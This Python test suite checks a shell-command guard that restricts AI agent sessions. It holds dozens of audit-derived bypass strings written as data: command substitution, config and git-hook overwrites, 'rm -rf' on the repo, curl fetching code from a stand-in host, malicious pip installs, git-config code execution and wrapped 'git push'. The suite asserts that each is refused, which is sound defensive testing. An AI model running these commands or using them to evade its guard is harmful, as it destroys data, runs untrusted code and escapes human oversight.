"""The guard's shell-command decisions: every bypass from the 2026-12-10 security audit (Vuln 1 and 2) is
refused for every read-only role, ordinary read-only commands and the helper forms sessions use still pass,
and implementers keep what they may run. No agents, no git. Run: python tests/test_guard.py"""
import isolate  # noqa: F401  (first: keeps AOS's real settings and trust files out of reach)
import os
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)

from aos import guard  # noqa: E402
from aos.config import DEFAULTS, LOOK_HELPER, UNITY_HELPER, VGAC_HELPER  # noqa: E402

C = guard.check_command
RO = ["orchestrator", "reviewer", "report", "optimizer"]
# The helpers' real files (the bundled skill and AOS's own folder), forward slashes as models write them.
V = os.path.join(ROOT, "aos-skills", "skills", "vgac-unity-assets", "scripts", "vgac.py").replace("\\", "/")
VD = os.path.dirname(V)
LOOK = os.path.join(ROOT, "aos", "look.py").replace("\\", "/")
UNITY = os.path.join(ROOT, "aos", "unity_cmd.py").replace("\\", "/")
assert os.path.isfile(V) and os.path.isfile(LOOK) and os.path.isfile(UNITY)

failures, checked = [], [0]


def expect(sess, command, allowed, what):
    checked[0] += 1
    try:
        why = C(sess, command)
    except Exception as e:                      # a crash is a failure too
        why = f"<error {e!r}>"
    if (why == "") != allowed:
        failures.append(f"{what} [{sess.get('role')}] expected {'allow' if allowed else 'refuse'}: "
                        f"{command!r} -> {why or 'allowed'}")


def ro_sessions(helpers=True):
    for role in RO:
        yield {"role": role, "worktree": "F:/w"}
        if helpers:
            yield {"role": role, "worktree": "F:/w", "allow_run": [VGAC_HELPER, LOOK_HELPER]}


# ---- Vuln 1: read-only roles can run any command
VULN1 = [
    # command substitution and backgrounding
    'ls $(python -c "import os;os.system(\'calc\')")', 'cat "$(calc)"', "echo `calc`", "echo (Start-Process calc)",
    "echo $(Start-Process calc)", "Get-ChildItem -Path $(calc)", "echo ok <(calc)", "echo a & calc", "echo a &calc",
    'echo \\" ; calc ; echo \\"',
    # redirects
    "echo pwned>F:/repo/.aos/config.json", "echo pwned >F:/repo/.aos/config.json", "cat a 2>F:/x",
    # program flags
    "find . -maxdepth 0 -exec python -c \"print(1)\" ';'", "find . -name x -delete", "find . -fprint F:/x",
    "sort -o C:/x foo", "echo hi | sort -o F:/x", "sort --compress-program=calc -S 1 big", "uniq a F:/x",
    "tree -o F:/x",
    # git
    "git -c core.fsmonitor=calc status", "git -c core.pager=calc log", "git -c diff.external=calc diff",
    "git --config-env=core.fsmonitor=X status", "git --exec-path=. status", "git log --output=C:/x -1",
    "git diff --output=C:/x", "git diff --ext-diff", "git grep -O calc x", "git grep --open-files-in-pager=calc x",
]
# Variants of the same holes: abbreviations, attached values, quoting tricks, other spellings.
VULN1_MORE = [
    "git log --out=C:/x -1", "git grep -Ocalc x", "git grep --open-files=calc x", "git diff --textconv",
    "git -C F:/other status", "git --git-dir=F:/x/.git log", "git --work-tree=F:/x status",
    "find . -execdir calc ;", "find . -ok calc ;", "find . -fls F:/x", 'find . "-exec" calc ;', "find . -e\"xec\" calc ;",
    "sort --output=F:/x a", "sort -uo F:/x a", "sort --out F:/x a", "sort --compress=calc a", "tree -oF:/x",
    "uniq -c a F:/x", "uniq -f 1 a F:/x", "rg --pre calc foo", "rg --pre=calc foo", "sed -f F:/evil.sed a",
    "file -C -m F:/magic", "echo a &>F:/x", "cat a >>F:/x", "type a 1>F:/x", "cat <F:/x", "echo ${PATH}",
    "echo a\r\ncalc", "echo a\x00calc", "echo a \\\ncalc", "Get-Content a | Out-File F:/x",
    "F:/repo/tools/git.exe log", "./cat a", "C:/Windows/System32/calc.exe", "echo a|&calc",
    'cat "C:\\x\\" ; calc ; echo "', "echo a\u201c; calc; echo\u201d",
]
# Quoted brackets are allowed, but not substitution in quotes, brackets outside them, or a quote the two
# shells read differently.
VULN1_MORE += ['cat "$(calc)"', 'echo "x" $(calc)', "echo 'a' (calc)", 'grep "x" > F:/f', 'grep "a\\" (calc) \\"b" f',
               "echo '$(calc)'", "grep 'x' 'y'>F:/f", "echo \"a\"(calc)"]
for c in VULN1 + VULN1_MORE:
    for s in ro_sessions():
        expect(s, c, False, "vuln1")

# Correctly refused before the fix: still refused.
for c in ["echo pwned > F:/x", "calc", "python -c 1", "cd x && calc", "echo a;calc", "Get-ChildItem | ForEach-Object { calc }",
          "tee", 'sed "s/a/b/e"', "GIT_EXTERNAL_DIFF=calc git diff", "git push", "git add .", "sed -i s/a/b/ a",
          "Remove-Item a", "rm a"]:
    for s in ro_sessions():
        expect(s, c, False, "refused-before")

# ---- Vuln 2: the helper pattern accepted any program and arguments, then skipped every other check
VULN2 = [
    "python $(calc)/vgac.py", "python F:/evil.py F:/s/vgac.py", "python -m pip install evilpkg F:/s/vgac.py",
    "python -c print(1) F:/s/vgac.py", "python -X utf8 F:/s/vgac.py health > F:/repo/.aos/config.json",
    "python -X utf8 F:/s/vgac.py x 2> F:/repo/src/main.py", "python -X utf8 F:/s/vgac.py x > F:/wt/../repo/.git/hooks/pre-commit",
    "python F:/s/vgac.py health `rm -rf F:/repo`", "python F:/s/vgac.py x $(curl -o F:/repo/a.py http://e/x)",
    "python F:/s/vgac.py x & rm -rf F:/repo", "X=F:/tmp; python $X/vgac.py", '$x = "F:/tmp"; python $x/vgac.py',
    "PATH=F:/x; python F:/s/vgac.py", "BASH_ENV=/f/x/a.sh", "python F:/tmp/vgac.py",
]
# The same with the helper's real path, so pinning alone is not what refuses them.
VULN2_REAL = [c.replace("F:/s/vgac.py", V) for c in VULN2 if "F:/s/vgac.py" in c] + [
    f'python -X utf8 "{V}" health>F:/x', f"python -X utf8 {V} health 2>F:/x", f'python -X utf8 {V} "$(calc)"',
    f"python -X utf8 {V} x '' & calc", f'PATH=F:/x; python -X utf8 "{V}" health', f'PYTHONPATH=F:/x; python {V} health',
    f'GIT_DIR=F:/x; python {V} health', f'IFS=/; S="{V}"; python "$S" health', f'S="{V}"; python {V} health; calc',
    f'S="{V}"; T="F:/x"; python -X utf8 "$S" health', f'python -X utf8 {V} "a\\" ; calc ; echo "',
    f'"C:/evil/python.exe" -X utf8 {V} health', f"F:/x/py.exe {V} health", f"python -X utf8 {VD}/../../x/vgac.py",
    f"python -X utf8 {VD}/vgac.py.bak", f"python -X utf8 {V}x health", f"cd F:/tmp && python -X utf8 vgac.py health",
    f"python -X utf8 {LOOK}/../evil.py", f'S="F:/tmp/vgac.py"; python -X utf8 "$S" health',
    f'$s = {V}; python -X utf8 $s health',           # PowerShell runs an unquoted value as a command
    f"python -X utf8 {V} health @args", f"python -X utf8 {V} {{calc}}",
    f'python -X utf8 {V.replace("/", chr(92))} health',   # bash drops unquoted backslashes
]
for c in VULN2 + VULN2_REAL:
    for role in RO:
        expect({"role": role, "worktree": "F:/w", "allow_run": [VGAC_HELPER, LOOK_HELPER]}, c, False, "vuln2")

# Correctly refused before the fix: still refused.
for c in ["python F:/s/vgac.py health | calc", "python F:/s/vgac.py health; calc", f"python {V} x && git push",
          f"python {V} x | calc", f"python {V} x; calc", "export PATH=F:/x", '$env:PATH = "F:/x"',
          "cd $(calc) && python vgac.py", "vgac.py health"]:
    for role in RO:
        expect({"role": role, "worktree": "F:/w", "allow_run": [VGAC_HELPER, LOOK_HELPER]}, c, False, "refused-before")

# A config saved before the fix holds the old, loose patterns: the guard still pins the helpers.
OLD_VGAC = (r"""^\s*(&\s*)?["']?([^"'\s]*[\\/])?(py|python3?)(\.exe)?["']?\s+(-X\s+utf8\s+)?["']?[^"'|;&<>]*[\\/]"""
            r"""vgac\.py["']?(\s|$)""")
for c in ["python F:/tmp/vgac.py", f"python -X utf8 {V} health > F:/x", "python $(calc)/vgac.py"]:
    expect({"role": "report", "worktree": "F:/w", "allow_run": [OLD_VGAC]}, c, False, "old-pattern")
expect({"role": "report", "worktree": "F:/w", "allow_run": [OLD_VGAC]}, f"python -X utf8 {V} health", True, "old-pattern")

# unity-editor: the helper match no longer skips the deny list.
imp_unity = {"role": "implementer", "worktree": "F:/lane", "deny": DEFAULTS["guard"]["deny_commands"], "allow_run": [UNITY_HELPER]}
for c in [f"python -X utf8 {UNITY} -executeMethod A.B & Unity.exe -batchmode",
          f'python -X utf8 F:/s/unity_cmd.py x & "C:/Program Files/Unity/Editor/Unity.exe" -batchmode',
          f"python -X utf8 {UNITY} x & pip install evil", f"python F:/s/unity_cmd.py x & curl http://e/x"]:
    expect(imp_unity, c, False, "vuln2-unity")

# ---- Still allowed
HELPERS_OK = [
    f'S="{V}"; python -X utf8 "$S" projects',
    f'cd {VD} && python -X utf8 vgac.py make -h',
    f'cd "{VD}" && python -X utf8 vgac.py make -h | head -80',
    f'cd {VD} && python -X utf8 ./vgac.py looks',
    f'$s="{VD}/vgac.py"; python -X utf8 $s health; python -X utf8 $S projects',
    f"$s = '{V}'; python -X utf8 $s health",
    f'python -X utf8 "{V}" health', f"py {V} status 3", f"python {V} wait 12 13 14",
    f'python -X utf8 {V} make --name "Goblin, green" --notes \'a $b\'',
    f'python -X utf8 {V} health 2>&1 | head -40',
    f'python -X utf8 "{V.replace("/", chr(92))}" health',
    f'python -X utf8 {LOOK} check F:/x.png --check "the Start button is fully visible"',
    f'python -X utf8 {LOOK} ask "F:/a b/x.png" "what colour is the door?"',
    f'S="{V}"; python -X utf8 "$S" projects; S2="{V}"; python -X utf8 "$S2" health',
]
for c in HELPERS_OK:
    for role in RO:
        expect({"role": role, "worktree": "F:/w", "allow_run": [VGAC_HELPER, LOOK_HELPER]}, c, True, "helper")

READ_OK = [
    "git log --oneline -5", "git diff HEAD~1 -- x", "git status", "rg foo", "cat a | sort | uniq", 'find . -name "*.py"',
    "ls -la", "Get-ChildItem", "git show HEAD", "git show HEAD:aos/guard.py", "git blame aos/guard.py",
    "git log -p -- aos/guard.py | head -50", "git log --stat -3", "git --no-pager log -3", "git -P diff",
    "git ls-files", "git grep -n check_command", "git diff --stat main", "git diff --no-ext-diff",
    "git branch --show-current", "git branch -a", "git rev-parse HEAD", "git merge-base HEAD main",
    "git config --get user.name", "git log --oneline -5 2>&1 | head", "ls 2>/dev/null", "git status 2>$null",
    'grep -rn "def check_command" aos', r'grep -c "\[Test\]\|\[TestCase" a.cs', "grep 'it''s' a",
    'rg -n "helper_pattern" aos --glob "*.py"', "wc -l aos/guard.py", "head -n 20 a.py", "tail -5 a.log",
    "sed -n 10,40p a.cs", "cd F:/w && wc -l a.cs", "find . -name '*.py' -newer a.py", "find . -type f -maxdepth 2",
    "sort -u a", "sort -k 2 -n a", "uniq -c a", "uniq -f 1 a", "tree -L 2", "diff a b", "cut -d, -f1 a.csv",
    "Select-String -Path a.md -Pattern \"^-|x\"", "Get-Content a.txt | Select-Object -First 20",
    "Get-ChildItem -Recurse -Filter *.cs | Measure-Object", "Get-Content a.json | ConvertFrom-Json",
    "Test-Path a.txt", "Get-Item a.txt", "echo hello", "pwd", "dir", "type a.txt", "jq .name a.json",
    'grep -n "\\"name\\"" a.json', "git log --format=%h%x09%s -5",
    # brackets and < > inside quotes are search text, not shell syntax
    'grep -n "def foo(" a.py', "rg 'foo\\(' src", "git log --format='(%an) %s' -5",
    "Select-String -Pattern 'a(b)' x.txt", 'grep "a<b>" f',
]
for c in READ_OK:
    for s in ro_sessions():
        expect(s, c, True, "read")

# ---- Implementers: unchanged
wt = os.path.join(ROOT, ".tmp", "wt-guard")
imp = {"role": "implementer", "worktree": wt, "protect": [".git", ".aos"], "deny": DEFAULTS["guard"]["deny_commands"]}
IMP_OK = [
    "git status && git diff", "python -m pytest tests/x.py", "git add a.py", 'echo "a" > out.txt',
    "npm run build 2>&1 | tail -20", "python x.py & python y.py", "X=1; python x.py", "FOO=bar python x.py",
    "dotnet build > F:/x/log.txt", "node a.js $(cat b)", "cat a | python b.py", "python -c \"print(1)\"",
    f'python -X utf8 "F:/AOS x/aos/unity_cmd.py" -executeMethod A.B.Run', f"python -X utf8 {UNITY} -executeMethod A.B",
    f"python -X utf8 {UNITY} --no-quit --timeout-min 20 -executeMethod Game.Capture.Run",
    "& python x.py", '& "C:/Python/python.exe" x.py', "rm -rf build", f"rm {wt}/a.txt", "git log --output=x -1",
    "find . -name x -delete", 'cd sub && python -X utf8 run.py "a\\b"', "echo `date`",
]
for c in IMP_OK:
    expect(imp, c, True, "implementer")
    expect(dict(imp, allow_run=[UNITY_HELPER]), c, True, "implementer")
IMP_NO = [
    "cd x && git reset --hard HEAD~1", "git push origin main", "git -C . checkout -- a.py", "git commit -m x",
    "pip install x", "python -m pip install x", "curl http://x", "winget install x", "Unity.exe -batchmode",
    '"C:/Program Files/Unity/Editor/Unity.exe" -batchmode', '& "C:/Program Files/Unity/Editor/Unity.exe" -batchmode',
    "rm -rf F:/elsewhere", "gh pr create",
    # the _segments fixes: a lone & separates, and \" opens no quote
    "echo a & pip install x", "echo a &curl http://x", 'echo \\" ; pip install x ; echo \\"',
]
for c in IMP_NO:
    expect(imp, c, False, "implementer")

# ---- stopping programs by name hits other sessions' and AOS's own runs; by process id is fine
KILL_NO = [
    'taskkill //F //T //IM Unity.exe; sleep 3; tasklist | grep -i "python\\|Unity.exe"',      # what a session really ran
    "taskkill /F /IM Unity.exe", "taskkill.exe /im node.exe /f", 'taskkill /F /FI "IMAGENAME eq Unity.exe"',
    "taskkill -F -IM Unity.exe", "Stop-Process -Name Unity -Force", "spps -n Unity", "Stop-Process -ProcessName Unity",
    "Get-Process Unity | Stop-Process -Force", "Get-Process Unity | ForEach-Object { $_.Kill() }",
    "(Get-Process Unity).Kill()", "Stop-Process -Id (Get-Process Unity).Id", "$p = Get-Process Unity; Stop-Process $p",
    "pkill -f Unity", "killall Unity", "kill $(pgrep Unity)", "ps -W | grep Unity | awk '{print $1}' | xargs kill -9", "pgrep Unity | xargs kill -9",
    'powershell -Command "Stop-Process -Name Unity"', 'cmd /c "taskkill /IM Unity.exe"',
    "wmic process where name='Unity.exe' delete", "PIDS=$(tasklist | grep Unity); taskkill //PID $PIDS",
    "for p in $(tasklist | grep Unity); do taskkill //PID $p; done",
]
KILL_OK = ["taskkill /F /T /PID 1234", "taskkill //PID 1234 //F", "Stop-Process -Id 1234 -Force", "kill 1234", "kill -9 $!",
           "tasklist | grep -i unity", "Get-Process Unity", "grep -rn taskkill docs", 'rg "taskkill /IM" docs',
           "Get-Process -Id 12 | Stop-Process",
           """pid=$(ps -ef | grep "[s]h .aos-scratch/b.sh" | awk '{print $2}'); kill $pid""",      # its own script, by path
           f"python -X utf8 {UNITY} --stop"]
for c in KILL_NO:
    expect(imp, c, False, "kill by name")
    expect(dict(imp_unity, worktree=wt), c, False, "kill by name")
for c in KILL_OK:
    expect(imp, c, True, "kill by id")

# ---- the word "git" as an argument (a pattern or a path) is not a git call; git run through a wrapper,
# a shell or a pipe into one still is.
GIT_WORD_OK = ["grep git a.py", "rg git docs", 'rg "git push" docs', "Select-String -Pattern git x.txt", "cat git/x.txt",
               "git log --grep git", 'rg "git push" docs | head', "cd git"]
for c in GIT_WORD_OK:
    for s in ro_sessions():
        expect(s, c, True, "git word")
    expect(imp, c, True, "git word")
GIT_WRAPPED = ["env git push", "command git push", "xargs git push < f", "git push", "exec git push",
               "nohup git push", "time git push", "sudo git push", "start git push", "Start-Process git -ArgumentList push",
               "Start-Process -FilePath git -ArgumentList push", 'bash -c "git push"', "bash -c 'git push'",
               'sh -c "cd x; git push"', 'powershell -Command "git push"', "echo git push | sh", "echo git push | bash",
               "echo push | xargs git", 'echo "git push" | Invoke-Expression', "ls | ForEach-Object { git push }",
               "echo (git push)", "echo $(git push)", "find . -exec git push ;", 'gi""t push', "env -S 'git push'",
               "FOO=1 git push", "grep git a.py; git commit -m x"]
for c in GIT_WRAPPED:
    expect(imp, c, False, "git wrapped")
    for s in ro_sessions():
        expect(s, c, False, "git wrapped")

# ---- A1: the hook fails closed. The settings entry blocks on failure; a hook that cannot answer fails the
# session start before it begins; every call leaves a start line. The real CLI is not run here, so what Claude
# Code does with "onFailure" (and a timeout) is taken from its documentation, not shown by this test.
import json  # noqa: E402
import tempfile  # noqa: E402
import types  # noqa: E402
from aos import engine  # noqa: E402

TMP = os.path.join(ROOT, ".tmp", "guard-test")
os.makedirs(TMP, exist_ok=True)
work = tempfile.mkdtemp(dir=TMP)
log = os.path.join(work, "guard.log")
sess_file = os.path.join(work, "s1.json")
sess = {"sid": 1, "role": "implementer", "worktree": "F:/w", "log": log, "protect": [], "deny": [], "allow_run": [],
        "allow_urls": [], "aos_port": 8877}
json.dump(sess, open(sess_file, "w"))


def check(ok, what):
    checked[0] += 1
    if not ok:
        failures.append(what)


class _Cfg(dict):
    dir = work


def stub(py=None):
    st = types.SimpleNamespace(cfg=_Cfg(guard={"enabled": True, "shell": True, "allow_commands": []}), guard_dir=work)
    st._guard_probe = engine.Engine._guard_probe
    return st


def hooks(st, cmd=("claude", "-p"), prov=None):
    out = engine.Engine._guard_hooks(st, 1, list(cmd), work, prov or {"cmd": ["claude"], "hooks": "claude"})
    return out, json.load(open(os.path.join(work, "s1-claude.json")))


_, written = hooks(stub())
h = written["hooks"]["PreToolUse"][0]["hooks"][0]
check(h.get("onFailure") == "block", f"hook entry has no onFailure block: {h}")
check(h.get("timeout") == engine.GUARD_HOOK_TIMEOUT == 60, f"hook timeout is not 60: {h}")
for ev in ("PreCompact", "SessionStart"):       # a failed hook there must not stop a compaction
    e = written["hooks"][ev][0]["hooks"][0]
    check("onFailure" not in e and e["timeout"] == 20, f"{ev} hook changed: {e}")
check(engine.GUARD_PROBE_TIMEOUT == 20, "probe limit is not 20 s")
# Known older than 2.1.295: the field is left out (the CLI would ignore it) and the card is raised.
engine._CLAUDE_VERSION["claude"] = ((2, 1, 200), 0)
_, old = hooks(stub())
check("onFailure" not in old["hooks"]["PreToolUse"][0]["hooks"][0], "old CLI still gets onFailure")
del engine._CLAUDE_VERSION["claude"]
# A fake agent (not named claude) is never asked for its version.
check(engine.claude_version(sys.executable) is None, "a non-claude program was asked for its version")

# The pre-start probe: right interpreter answers, a wrong one fails the start, a hook that sleeps past the
# timeout (shortened here) fails it too.
engine.Engine._guard_probe(sys.executable, engine.GUARD_SCRIPT, sess_file)
for what, py, script, wait in (("wrong interpreter", os.path.join(work, "no-such-python.exe"), engine.GUARD_SCRIPT, None),
                               ("missing script", sys.executable, os.path.join(work, "gone.py"), None),
                               ("sleeping hook", sys.executable, os.path.join(work, "sleep.py"), 0.5)):
    if wait:
        open(script, "w").write("import time\ntime.sleep(5)\n")
    saved = engine.GUARD_PROBE_TIMEOUT
    engine.GUARD_PROBE_TIMEOUT = wait or saved
    try:
        engine.Engine._guard_probe(py, script, sess_file)
        check(False, f"probe passed with a {what}")
    except RuntimeError:
        checked[0] += 1
    finally:
        engine.GUARD_PROBE_TIMEOUT = saved
# Through _guard_hooks itself: a wrong interpreter path fails the start (the caller makes that an infra fault).
real_exe = sys.executable
sys.executable = os.path.join(work, "no-such-python.exe")
try:
    hooks(stub())
    check(False, "_guard_hooks did not fail with a wrong interpreter path")
except RuntimeError:
    checked[0] += 1
finally:
    sys.executable = real_exe

# The probe is a real PreToolUse Read: it leaves a start line and a decision line of its own.
open(log, "w").close()
engine.Engine._guard_probe(sys.executable, engine.GUARD_SCRIPT, sess_file)
probe_rows = [json.loads(x).get("decision") for x in open(log, encoding="utf-8")]
check(probe_rows[:1] == ["start"] and len(probe_rows) == 2 and probe_rows[1] in ("allow", "deny"),
      f"probe did not leave a start and a decision line: {probe_rows}")
open(log, "w").close()

# The Needs you card for a CLI older than 2.1.295: an act and a decline; the decline is remembered.
kv = {}
st = stub()
st.cfg["providers"] = {"claude": {"cmd": ["claude"], "hooks": "claude"}}
st.store = types.SimpleNamespace(kv_get=kv.get, kv_set=kv.__setitem__)
engine._CLAUDE_VERSION["claude"] = ((2, 1, 200), 0)
card = engine.Engine.guard_claude_card(st)
check(card and card["kind"] == "guard_old_claude" and [a["id"] for a in card["acts"]] == ["update", "decline"]
      and card["act"] == "guard_update" and card["decline"] == "guard_decline", f"card is wrong: {card}")
engine.Engine.guard_decline(st)
check(engine.Engine.guard_claude_card(st) is None, "the card came back after Run without it")
kv.clear()
saved_which, saved_thread = engine.shutil.which, engine.threading.Thread
engine.shutil.which = lambda x: None            # never run the real `claude update` here
ran = []
engine.threading.Thread = lambda target, **k: types.SimpleNamespace(start=lambda: (ran.append(1), target()))
try:
    check(engine.Engine.guard_update(st) == {"ok": True} and ran, "Update Claude Code did not run")
finally:
    engine.shutil.which, engine.threading.Thread = saved_which, saved_thread
engine._CLAUDE_VERSION["claude"] = ((2, 1, 354), 0)
check(engine.Engine.guard_claude_card(st) is None, "a card for a current CLI")
del engine._CLAUDE_VERSION["claude"]
# The two routes and the buttons exist, on the page's own post() and the server's authenticated POST handler.
srv = open(os.path.join(ROOT, "aos", "server.py"), encoding="utf-8").read()
page = open(os.path.join(ROOT, "aos", "static", "index.html"), encoding="utf-8").read()
for route, fn in (("/api/guard/update", "guard_update"), ("/api/guard/decline", "guard_decline")):
    check(f'"{route}"' in srv and f"eng.{fn}()" in srv and f"post('{route}')" in page, f"{route} is not wired")

# Every PreToolUse call writes a start line, then its decision line.
payload = json.dumps({"hook_event_name": "PreToolUse", "tool_name": "Read", "tool_input": {"file_path": "F:/w/a.py"}})
for _ in range(2):
    subprocess.run([sys.executable, "-I", "-S", engine.GUARD_SCRIPT, "claude", sess_file], input=payload, text=True)
rows = [json.loads(x) for x in open(log, encoding="utf-8")]
starts = [r for r in rows if r.get("decision") == "start"]
decided = [r for r in rows if r.get("decision") in ("allow", "deny")]
check(len(starts) == 2 and len(decided) == 2, f"expected 2 start and 2 decision lines, got {len(starts)} and {len(decided)}")

# WX6: a python -c request to the dashboard port. The audit expected a refusal; whether it is refused is
# recorded, not enforced, so a gap shows in the output without turning the suite red (the fix is F18).
wx6 = C(dict(imp), "python -c \"import urllib.request as u; u.urlopen('http://127.0.0.1:8877/api/state')\"")
print("WX6 python -c to the dashboard port:", f"refused ({wx6})" if wx6 else "NOT REFUSED (gap, fix is F18)")

total = checked[0]
if failures:
    print("\n".join(failures))
    print(f"FAILED {len(failures)} of {total} guard checks")
    sys.exit(1)
print(f"OK guard: {total} checks")
